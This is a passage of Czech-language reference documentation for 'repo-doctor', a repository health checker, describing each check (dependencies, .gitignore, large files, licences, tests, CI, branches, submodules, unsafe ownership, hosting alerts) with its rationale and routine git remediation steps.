2. Major aktualizace plánuj s changelogem a testy.

### deps-unmaintained

**Opuštěné nebo zastaralé balíčky** · ◆ MED · potřebuje síť

**Co hledá:**

Využívá odpovědi registrů PyPI a npm, které sken stahuje i pro `deps-outdated` (žádné další dotazy), a jen pro přímé závislosti. Hlásí: npm balíček označený jako `deprecated` (MED, vypíše se důvod autora), PyPI projekt s klasifikátorem `Development Status :: 7 - Inactive` (MED) a PyPI balíček, jehož poslední vydání je starší než 3 roky (LOW). Závislosti jen pro vývoj se u „opuštěných“ přeskakují a u `deprecated` mají LOW. Vyžaduje síť.

**Proč to vadí:**

Balíček bez údržby nedostane opravy zranitelností a časem přestane fungovat s novými verzemi jazyka. Autor často sám napíše, čím ho nahradit.

**Postup:**

1. Přečti si zprávu o `deprecated`, obvykle ukazuje na nástupce.
2. Najdi udržovanou alternativu, nebo kód převezmi do projektu (pozor na licenci).
3. Je-li balíček záměrně hotový a stabilní (malá knihovna), dej nález do allowlistu.

### deps-unpinned

**Nepřipnuté verze závislostí** · ● LOW

**Co hledá:**

Hledá závislosti, jejichž verzi nic neupevňuje: v `package.json` hodnoty `*`, `latest`, prázdné, git adresy a GitHub zkratky `uživatel/repo` bez `#ref`; v `requirements*.txt` řádky bez verze a `git+` adresy bez `@ref`; v `pyproject.toml` závislosti `jméno @ git+…` bez `@ref`; v `Cargo.toml` verzi `*` a git závislosti bez `rev` nebo `tag`. Obyčejné rozsahy (`^1.2`, `>=2`) se nehlásí, ty řeší lockfile.

**Proč to vadí:**

Taková závislost se při každé instalaci může vyřešit na jiný kód, včetně nové a nezkontrolované verze nebo přepsané větve. Sestavení není reprodukovatelné a podvržená verze projde bez povšimnutí.

**Postup:**

1. Připni verzi: `requests==2.32.3`, `"lib": "1.4.2"` nebo `rev = "…"` v Cargu.
2. Git závislost připni na commit nebo tag (`#v1.2.0`, `@abc123`).
3. Rozsahy nech na lockfile a Renovate/Dependabot.

### disk-usage

**Velké regenerovatelné složky v neaktivním repu** · ● LOW

**Co hledá:**

U repozitářů bez commitu déle než `cleanup.inactive_days` (výchozí 60 dní) sečte velikost typických regenerovatelných složek – `node_modules`, `.venv`/`venv`, `target`, `dist`, `build`, `.next`, `__pycache__`, `.pytest_cache`, `.mypy_cache`, `.ruff_cache`, `.gradle`, `.terraform` (seznam `cleanup.dirs`). Počítají se jen složky, které git ignoruje (`git check-ignore`) a které neobsahují žádný sledovaný soubor; symlinky se nenásledují. Nález vznikne, když součet přesáhne `cleanup.min_mb` (výchozí 200 MB).

**Proč to vadí:**

Závislosti a build výstupy starých projektů zabírají často desítky GB, přitom je jde kdykoli znovu vytvořit (`npm ci`, `uv sync`, `cargo build`).

**Postup:**

1. Otevři obrazovku **Úklid** (`6`): tabulka rep s místem k uvolnění, předvybraná jsou neaktivní repa bez změn. Mezerníkem upravíš výběr, Enter po potvrzení přesune složky **do koše** (freedesktop Trash – jde je obnovit). Trvalé smazání (`D`) chce dvě potvrzení.
2. Nebo z příkazové řádky: `repo-doctor clean` (jen náhled) a `repo-doctor clean --apply` (do koše). `--all` přidá i aktivní repa, `--include-dirty` repa s necommitnutými změnami, `--duplicates` celé duplicitní klony bez změn.
3. repo-doctor nikdy nesmaže nic sledovaného gitem, nic mimo repozitář, složku, ve které běží proces (Linux `/proc`), ani nic v repu cizího vlastníka. Před smazáním vše znovu ověří.

### gitignore-incomplete

**Neúplný .gitignore** · ◆ MED · opravitelné automaticky

**Co hledá:**

Podle ekosystému ověří (`git check-ignore`), že jsou ignorované běžné položky: `.env`, `.env.*` a dále `__pycache__/`, `.venv/`, `dist/` (Python), `node_modules/`, `dist/` (Node), `target/` (Rust), `*.test` (Go). Globální excludes uživatele se nepočítají – nesdílí se s ostatními.

**Proč to vadí:**

Chybějící pravidla vedou k omylem commitnutým tajemstvím a zbytečně velkým repozitářům.

**Postup:**

1. Oprava (`f`) doplní chybějící řádky do samostatného bloku s komentářem `# repo-doctor: doplněno <datum>`, bez duplicit.

### gitignore-missing

**Chybí .gitignore** · ◆ MED · opravitelné automaticky

**Co hledá:**

Repozitář nemá `.gitignore`.

**Proč to vadí:**

Bez něj se snadno commitnou `.env`, virtuální prostředí, `node_modules` nebo build výstupy.

**Postup:**

1. Oprava (`f`) vytvoří `.gitignore` podle zjištěného ekosystému (Python, Node, Rust, Go).

### large-files

**Velké soubory mimo Git LFS** · ◆ MED

**Co hledá:**

Hledá soubory nad `limits.large_file_mb` (výchozí 5 MB) a binárky nad `limits.binary_file_kb` (výchozí 1 MB) v aktuálním stromu i v historii (`git rev-list --objects --all` + `git cat-file --batch-check`). Soubory spravované Git LFS se nehlásí.

**Proč to vadí:**

Velké bloby zpomalují každý klon a fetch a z historie nezmizí smazáním.

**Postup:**

1. Pro nové binárky použij Git LFS (`git lfs track "*.zip"`).
2. Z historie je odstraníš `git filter-repo --strip-blobs-bigger-than 5M` (přepis historie – rozhodnutí je na tobě).

### lfs-not-applied

**Soubory určené pro Git LFS uložené přímo v gitu** · ◆ MED

**Co hledá:**

Platí jen pro repa, jejichž `.gitattributes` obsahuje `filter=lfs`. Pro soubory v HEAD větší než 1 KB zjistí atribut `filter` a ty, které mají jít přes LFS, ale v gitu jsou uložené celé (LFS pointer má jen pár set bajtů), nahlásí. Soubory jsou jen čteny, nic se nestahuje.

**Proč to vadí:**

Takový soubor zvětšuje každý klon, i když tým věří, že LFS ho řeší. Bývá to po commitu na stroji bez nainstalovaného `git-lfs` nebo po přidání pravidla až dodatečně.

**Postup:**

1. Nainstaluj `git-lfs` a spusť `git lfs install`.
2. Převeď existující soubory: `git add --renormalize <soubor>` a commit.
3. Chceš-li převést i historii, použij `git lfs migrate import --include="<vzor>"` (přepis historie – rozhodnutí je na tobě).

### license-compat

**Licence závislosti nemusí být slučitelná** · ● LOW · potřebuje síť

**Co hledá:**

Zjistí licence **přímých** závislostí z registrů – Python z PyPI (`license_expression`, `license`, klasifikátory), npm z registry, Rust z crates.io; Go se nezjišťuje (pkg.go.dev nemá stabilní API). Odpovědi se cachují stejně jako u `deps-outdated`, v offline režimu se kontrola přeskočí. Pokud má projekt **permisivní licenci** (MIT, Apache-2.0, BSD, ISC…), hlásí závislosti se **silně copyleftovou** licencí (GPL, AGPL, SSPL, EUPL, OSL) a závislosti bez licence nebo s licencí, kterou nezná. Licence se mapují na SPDX identifikátory vlastní tabulkou; u výrazu `A OR B` se bere volnější možnost, u `A AND B` přísnější (AND váže silněji než OR, závorky se respektují). Závislosti jen pro vývoj a build (`devDependencies`, `dev-dependencies`, `build-dependencies`, `[dependency-groups]`, `requirements-dev.txt` a podobné) se nekontrolují – do distribuce nejdou. Když registr neodpoví (síť, soukromý balíček), závislost se přeskočí; nehlásí se jako „bez licence“.

**Výstup je informativní – nejde o právní radu.**

**Proč to vadí:**

GPL/AGPL kód v projektu s permisivní licencí může (podle způsobu použití a distribuce) vyžadovat zveřejnění zdrojového kódu pod GPL. Kód bez licence ti autor formálně nedovolil použít vůbec.

**Postup:**

1. Ověř skutečnou licenci závislosti (repozitář, soubor LICENSE) – metadata v registru bývají nepřesná.
2. Zvaž, jak závislost používáš (knihovna linkovaná do distribuovaného programu vs. nástroj při vývoji) – u nejasných případů se poraď s právníkem.
3. Případně najdi alternativu s permisivní licencí, nebo požádej autora závislosti bez licence o doplnění.
4. Nález, který je v pořádku, skryješ allowlistem (`a` v kartě repa).

### license-missing

**Chybí licence** · ● LOW · opravitelné automaticky

**Co hledá:**

V kořeni repozitáře chybí `LICENSE`, `LICENCE`, `COPYING` nebo `UNLICENSE`.

**Proč to vadí:**

Kód bez licence nesmí nikdo legálně použít – ani když je repo veřejné.

**Postup:**

1. Oprava (`f`) přidá licenci podle `license` v konfiguraci (výchozí MIT; dále ISC, BSD-2-Clause, Unlicense).
2. Jméno se bere z `git config user.name`, rok z aktuálního data.

### line-endings

**Nejednotné konce řádků** · ● LOW

**Co hledá:**

Používá `git ls-files --eol` (stav v indexu, tedy to, co se commituje). Hlásí soubory se smíšenými konci řádků (LF i CRLF v jednom souboru) a repa, kde je část textových souborů v CRLF a část v LF, aniž by `.gitattributes` určoval pravidlo (`text`, `eol`). Soubory `.bat`, `.cmd`, `.ps1`, `.sln`, `.vbs`, `.reg` mohou CRLF mít legitimně.

**Proč to vadí:**

Smíšené konce řádků dělají v diffech šum (celý soubor „změněn“), lámou shell skripty (`\r` za shebangem) a vedou ke zbytečným konfliktům mezi systémy.

**Postup:**

1. Přidej do `.gitattributes` pravidlo: `* text=auto` (případně `*.sh text eol=lf`).
2. Sjednoť existující soubory: `git add --renormalize .` a commit.
3. Soubory se smíšenými konci oprav v editoru nebo `dos2unix`/`unix2dos`.

### lint-config-missing

**Chybí konfigurace linteru nebo formátovače** · ● LOW

**Co hledá:**

Platí pro Python a Node projekty s aspoň 5 zdrojovými soubory. Python: hledá `[tool.ruff]`, `[tool.black]`, `[tool.flake8]`, `[tool.pylint]`, `[tool.isort]` v `pyproject.toml`, soubory `ruff.toml`, `.flake8`, `.pylintrc`, sekce v `setup.cfg` a `tox.ini`. Node: `eslint.config.*`, `.eslintrc*`, `biome.json`, `.prettierrc*`, `deno.json`, klíče `eslintConfig` a `prettier` v `package.json`. Za konfiguraci se počítá i odpovídající hook v `.pre-commit-config.yaml`.

**Proč to vadí:**

Bez společného linteru a formátovače se styl liší soubor od souboru, chyby typu nepoužitá proměnná se najdou až při běhu a diffy jsou plné přeformátování.

**Postup:**

1. Python: přidej `[tool.ruff]` do `pyproject.toml` (`ruff check` + `ruff format`).
2. Node: `npm init @eslint/config` nebo `biome init`.
3. Spouštěj ho v pre-commit a v CI, ať ho nikdo neobchází.

### precommit-missing

**Chybí pre-commit** · ● LOW · opravitelné automaticky

**Co hledá:**

Kontroluje existenci `.pre-commit-config.yaml`.

**Proč to vadí:**

Pre-commit zachytí tajemství (gitleaks), velké soubory a formátovací chyby ještě před commitem.

**Postup:**

1. Oprava (`f`) přidá základní konfiguraci: gitleaks, trailing whitespace, end-of-file, velké soubory, detect-private-key a podle ekosystému ruff nebo eslint.
2. Po checkoutu větve spusť `pre-commit install`.

### project-docs-missing

**Chybí projektové dokumenty** · ● LOW

**Co hledá:**

Tři nezávislé podnálezy: **changelog** (repo má tagy, ale žádný `CHANGELOG*`, `HISTORY*`, `NEWS*`, `CHANGES*` ani `RELEASES*` v kořeni, `.github/`, `docs/` nebo `.gitlab/`), **security** (veřejné repo bez `SECURITY.md`; platí jen když hosting potvrdí viditelnost) a **contributing** (aspoň 3 autoři, ale žádný `CONTRIBUTING*`).

**Proč to vadí:**

Bez changelogu uživatelé nevědí, co se ve vydání změnilo. Bez SECURITY.md nemá kdo nahlásit zranitelnost, kam napsat, a tak ji zveřejní nebo mlčí. Bez CONTRIBUTING musí každý nový přispěvatel hádat pravidla.

**Postup:**

1. Changelog veď ve formátu Keep a Changelog, krátce a po vydáních.
2. `SECURITY.md`: kam hlásit (e-mail, privátní advisory) a jak rychle odpovídáš.
3. `CONTRIBUTING.md`: jak spustit testy, styl kódu, jak poslat PR.

### readme-links-broken

**Rozbité odkazy v README** · ● LOW

**Co hledá:**

Prochází Markdown odkazy a obrázky v `README.md` (mimo bloky kódu) a ověřuje, že relativní odkazy vedou na soubor nebo adresář, který je v repu (sledovaný nebo nesledovaný a neignorovaný). URL, kotvy, `mailto:` a odkazy mimo repo se přeskakují. Kontroluje se jen seznam souborů, na disk se nesahá. Nálezy jsou omezené na 25.

**Proč to vadí:**

Rozbitý odkaz v README je první věc, na kterou čtenář narazí: chybějící dokumentace, rozbitý obrázek nebo odkaz na přejmenovaný soubor. Působí to jako opuštěný projekt.

**Postup:**

1. Oprav cestu, nebo cíl vrať (`git mv` přejmenování často rozbije odkazy).
2. Pokud odkaz míří na vygenerovaný soubor, který v repu není, vygeneruj ho nebo odkaz odeber.
3. Odkazy s velkými a malými písmeny kontroluj opatrně: Linux je rozlišuje, GitHub také.

### readme-missing

**Chybí README** · ● LOW · opravitelné automaticky

**Co hledá:**

V kořeni repozitáře chybí `README*`.

**Proč to vadí:**

Bez README za půl roku nebudeš vědět, k čemu repo je a jak ho spustit.

**Postup:**

1. Oprava (`f`) vytvoří kostru README z názvu repa a zjištěného ekosystému.

### runtime-unpinned

**Nepřipnutá verze jazyka** · ● LOW

**Co hledá:**

Platí pro Python a Node projekty s aspoň 5 zdrojovými soubory. Python: hledá `requires-python` v `pyproject.toml`, `python_requires` v `setup.cfg`/`setup.py`, `python_version` v `Pipfile`, soubory `.python-version`, `runtime.txt`, `.tool-versions`, `mise.toml`. Node: `engines` nebo `volta` v `package.json`, `.nvmrc`, `.node-version`, `.tool-versions`, `mise.toml`.

**Proč to vadí:**

Bez určené verze jazyka funguje projekt „u mě“, na CI nebo u kolegy se stáhne jiná verze a chování se liší. Instalace na příliš starém interpretu pak končí nesrozumitelnou chybou.

**Postup:**

1. Python: `requires-python = ">=3.12"` v `pyproject.toml`, případně `.python-version`.
2. Node: `"engines": {"node": ">=20"}` v `package.json` nebo `.nvmrc`.
3. Stejnou verzi nastav v CI.

### scan-incomplete

**Nekompletní sken** · ● LOW

**Co hledá:**

Kontrola historie (tajemství, velké soubory) nestihla doběhnout v časovém limitu `limits.history_timeout_s` a byla korektně přerušena.

**Proč to vadí:**

Výsledek dané kontroly nemusí být úplný – nález v nedoběhnuté části historie mohl zůstat skrytý.

**Postup:**

1. Zvyš `limits.history_timeout_s` v `config.toml` nebo v `.repo-doctor.toml` daného repa.
2. Případně nainstaluj `gitleaks`, který je na velkých repech rychlejší.

### tests-missing

**Projekt bez testů** · ● LOW

**Co hledá:**

Platí pro repa s aspoň 5 zdrojovými soubory (Python, Node/TypeScript, Rust, Go; bez `node_modules`, `vendor` a testů). Hledá testy: adresáře `tests/`, `test/`, `__tests__/`, `spec/`, soubory `test_*.py`, `*_test.py`, `*_test.go`, `*.test.ts`, `*.spec.js` a podobně; u Rustu i `#[test]` a `#[cfg(test)]` ve zdrojácích. Žádný test se nespouští.

**Proč to vadí:**

Bez testů se každá změna ověřuje jen ručně a regrese se objeví až u uživatelů. Čím větší projekt, tím dražší je pozdější doplnění.

**Postup:**

1. Začni jedním testem nejdůležitější funkce (`pytest`, `vitest`, `cargo test`, `go test`).
2. Přidej příkaz do CI a pre-push (kontrola `tests-not-in-ci` pak ohlídá, že se opravdu spouští).
3. Malý skript nebo ukázkové repo testy mít nemusí, v takovém případě nález přidej do allowlistu.

### tests-not-in-ci

**Testy existují, ale CI je nespouští** · ● LOW

**Co hledá:**

Platí, když repo má testy i CI konfiguraci (`.github/workflows`, `.forgejo/workflows`, `.gitea/workflows`, `.gitlab-ci.yml`, `.woodpecker*`, `.circleci`, `Jenkinsfile`, `.travis.yml`…), ale v žádném z CI souborů není příkaz, který testy spouští (`pytest`, `tox`, `npm test`, `cargo test`, `go test`, `make test`, `gradle`, `mvn` a podobně). CI soubory skládané z jiných (`uses: ./…`, `include:`, `extends:`) nebo nečitelné se nehádají.

**Proč to vadí:**

Testy, které CI nespouští, časem přestanou procházet a nikdo si toho nevšimne. Zelený odznak v repu pak jen tvrdí, že je vše v pořádku.

**Postup:**

1. Přidej krok s testy do CI konfigurace (např. `pytest`, `npm test`).
2. Používáš-li vlastní skript nebo nástroj, který tento nález nepozná, dej nález do allowlistu.
3. Ověř, že CI opravdu běží a je zelená (kontrola `forge-ci-failing`).

### default-branch-behind

**Výchozí branche je pozadu za remote** · ● LOW

**Co hledá:**

Porovná výchozí branch s jejím upstreamem podle posledního fetch (bez síťového dotazu). S `repo-doctor scan --fetch` se nejdřív udělá fetch.

**Proč to vadí:**

Pracuješ nad starým stavem a riskuješ konflikty.

**Postup:**

1. `git pull --ff-only`.

### detached-head

**Detached HEAD** · ● LOW

**Co hledá:**

HEAD neukazuje na branch, ale přímo na commit.

**Proč to vadí:**

Nové commity v tomto stavu snadno ztratíš při přepnutí jinam.

**Postup:**

1. Vrať se na branch (`git switch main`) nebo vytvoř novou (`git switch -c <nazev>`).

### duplicate-clone

**Duplicitní klon** · ● LOW

**Co hledá:**

Napříč všemi sledovanými složkami hledá repozitáře se **stejným remotem** – SSH i HTTPS adresa téhož repa, aliasy z `~/.ssh/config` (porovnává se skutečný `HostName`), bez `.git` na konci, host malými písmeny – nebo se **stejným kořenovým commitem**, pokud remote nemají. Každý duplikát dostane nález s odkazem na ostatní klony a porovnáním stavu (větev, poslední commit, necommitnuté a nepushnuté změny). Hlavním klonem je ten s nejnovější aktivitou. Počítá se jen při skenu všech sledovaných složek.

**Proč to vadí:**

Dva klony téhož repa se rozjedou: změny v jednom chybí v druhém, snadno upravíš „ten špatný“ a zbytečně zabírají místo.

**Postup:**

1. Porovnej klony (`git -C <cesta> log --oneline -5`, `git status`) a zbytek práce přenes do hlavního klonu (push/pull, nebo `git fetch ../jiny-klon`).
2. Klon bez necommitnutých a nepushnutých změn smaž – repo-doctor ho sám nemaže; na obrazovce **Úklid** (`6`) ho po potvrzení přesune do koše.
3. Na přehledu pomůže seskupení podle remotu (`alt+g`).

### no-remote

**Repo bez remote (bez zálohy)** · ◆ MED

**Co hledá:**

Repozitář s alespoň jedním commitem nemá žádný remote.

**Proč to vadí:**

Bez remote neexistuje žádná záloha mimo tento disk.

**Postup:**

1. Vytvoř repo na hostingu a přidej remote: `git remote add origin <url>` a `git push -u origin main`.

### stale-branches

**Zastaralé lokální branche** · ● LOW

**Co hledá:**

Hlásí lokální branche, které jsou mergnuté do výchozí branche, nebo nemají commit déle než `limits.stale_branch_days` (výchozí 90). Nic nemaže.

**Proč to vadí:**

Staré branche zahlcují přehled a matou, co je rozpracované.

**Postup:**

1. Zkontroluj je (`git log main..<branch>`) a smaž ručně: `git branch -d <branch>`.

### stashes

**Zapomenuté stashe** · ● LOW

**Co hledá:**

Hlásí stashe starší než `limits.stash_days` (výchozí 30).

**Proč to vadí:**

Zapomenutý stash je práce, o které nikdo neví.

**Postup:**

1. Prohlédni: `git stash show -p stash@{N}`.
2. Použij (`git stash pop`) nebo zahoď (`git stash drop stash@{N}`).

### submodule-state

**Rozbité nebo nezabezpečené submoduly** · ◆ MED

**Co hledá:**

Porovnává submoduly v indexu (režim 160000) se záznamy v `.gitmodules`. Hlásí: submodul bez záznamu v `.gitmodules` (MED, klon repa pak selže hláškou „no submodule mapping“), záznam bez submodulu (LOW), submodul, který není stažený (LOW) a submodul s adresou `http://` nebo `git://` (MED). Žádná síť se nepoužívá.

**Proč to vadí:**

Submodul bez mapování rozbije každému klon s `--recurse-submodules`. Nešifrovaná adresa dovolí podvrhnout kód na cestě. Nestažený submodul vede k neúplnému buildu.

**Postup:**

1. Chybějící mapování doplň do `.gitmodules` (`git submodule add <url> <cesta>` nebo ručně) a commit.
2. Zbylý záznam odstraň: `git config -f .gitmodules --remove-section submodule.<jméno>` a commit.
3. Nestažený submodul: `git submodule update --init`. Adresu změň na `https://` nebo `ssh`.

### uncommitted

**Necommitnuté změny** · ● LOW

**Co hledá:**

Hlásí změněné, nesledované a konfliktní soubory (`git status`, bez zápisu indexu).

**Proč to vadí:**

Necommitnutá práce není nikde zálohovaná a snadno se ztratí.

**Postup:**

1. Commitni nebo ulož do stashe (`git stash push -m popis`).
2. Soubory, které do repa nepatří, přidej do `.gitignore`.

### unpushed

**Nepushnuté commity** · ◆ MED

**Co hledá:**

Pro každou lokální branch spočítá commity, které nejsou na upstreamu (nebo na žádném remote, pokud upstream nemá). Pracuje jen s lokálními daty – bez `fetch`.

**Proč to vadí:**

Commity, které existují jen na tomto disku, zmizí s ním.

**Postup:**

1. `git push` (případně `git push -u origin <branch>` pro novou branch).

### unsafe-ownership

**Nedůvěryhodný vlastník** · ● LOW

**Co hledá:**

Git odmítl s repem pracovat, protože jeho složka patří jinému uživateli než tomu, pod kterým běží repo-doctor (`fatal: detected dubious ownership in repository`). Typicky jde o repo zkopírované z jiného disku, připojený svazek, kontejner nebo složku vytvořenou přes `sudo`.

**Proč to vadí:**

Cizí repo může v `.git/config` nastavit příkazy, které by git spustil (hooky, filtry, `core.fsmonitor`…), proto ho git ve výchozím stavu odmítá. repo-doctor ho z bezpečnostních důvodů nijak neobchází: nespustí v něm žádný další příkaz gitu, nečte jeho `.repo-doctor.toml` a skóre nepočítá (v triáži je `–` a skupina **NELZE ZKONTROLOVAT**).

repo-doctor `safe.directory` nikdy sám nenastavuje a nepřebíjí ho ani přes `git -c`.

**Postup:**

1. Ověř, komu složka patří: `ls -ld <cesta>`.
2. Pokud je to tvoje repo s chybným vlastníkem, oprav vlastníka: `sudo chown -R "$USER" <cesta>`.
3. Pokud repu věříš a vlastníka měnit nechceš, povol ho ručně: `git config --global --add safe.directory <cesta>`.
4. Spusť sken znovu.

### forge-archived-active

**Archivované repo s lokální aktivitou** · ◆ MED · potřebuje hosting

**Co hledá:**

Repo je na hostingu archivované (jen pro čtení), ale lokálně má commity novější než poslední aktivita na hostingu nebo nepushnuté commity.

**Proč to vadí:**

Práci nepůjde pushnout a snadno se ztratí.

**Postup:**

1. Rozhodni: odarchivuj repo na hostingu, nebo práci přesuň do jiného repa.

### forge-ci-failing

**CI na výchozí branchi selhává** · ◆ MED · potřebuje hosting

**Co hledá:**

Poslední běh CI na výchozí branchi skončil chybou (GitHub Actions, Gitea/Forgejo Actions přes commit status, GitLab pipelines).

**Proč to vadí:**

Rozbitá hlavní větev blokuje ostatní a skrývá nové chyby.

**Postup:**

1. Otevři běh na webu (`w` v kartě repa) a oprav příčinu.

### forge-mirror-drift

**Lokální výchozí branche se liší od hostingu** · ● LOW · potřebuje hosting

**Co hledá:**

Porovná název výchozí branche a její poslední commit lokálně a na hostingu (jen přes API, bez fetch). Lokální náskok hlásí `unpushed`, tady jde o rozdíl názvu nebo chybějící commity z hostingu.

**Proč to vadí:**

Pracuješ nad jiným stavem, než je na hostingu (typicky přejmenované `master` → `main`).

**Postup:**

1. `git fetch` a `git pull --ff-only`.
2. Při přejmenování: `git branch -m master main && git branch -u origin/main main && git remote set-head origin -a`.

### forge-no-branch-protection

**Výchozí branche bez ochrany** · ● LOW · potřebuje hosting

**Co hledá:**

Výchozí branche nemá na hostingu ochranu (tam, kde to API umí zjistit; jinak je kontrola přeskočena). U archivovaných rep se nehlásí.

**Proč to vadí:**

Bez ochrany jde hlavní větev omylem force-pushnout nebo smazat.

**Postup:**

1. Zapni ochranu větve v nastavení repa na hostingu (zákaz force push a mazání, případně povinné review/CI).

### forge-security-alerts

**Otevřené bezpečnostní alerty** · ▲ HIGH · potřebuje hosting

**Co hledá:**

Počet otevřených alertů Dependabot a secret scanning na GitHubu (pokud k nim token má přístup). Ostatní hostingy alerty přes API neposkytují – kontrola je přeskočena.

**Proč to vadí:**

Hosting už problém našel; neřešený alert je známá díra.

**Postup:**

1. Projdi alerty na webu hostingu a vyřeš je (aktualizace závislosti, rotace tajemství).

### forge-stale-prs

**Neaktivní pull requesty a issues** · ● LOW · potřebuje hosting

**Co hledá:**

Otevřené PR/MR a issues bez aktivity déle než `limits.stale_pr_days` (výchozí 30). Informativní.

**Proč to vadí:**

Visící PR zastarávají a hromadí konflikty.

**Postup:**

1. Dokonči, zavři nebo okomentuj.

### forge-unknown-remote

**Remote ukazuje na neznámé repo** · ◆ MED · potřebuje hosting

**Co hledá:**

Remote patří k připojenému hostingu, ale API repo nezná (404) nebo k němu token nemá přístup (403) – smazané, přejmenované nebo převedené repo.

**Proč to vadí:**

Push i pull selžou a záloha, o které si myslíš, že existuje, neexistuje.

**Postup:**

1. Ověř repo na webu hostingu.
2. Oprav URL: `git remote set-url origin <nová-url>`.
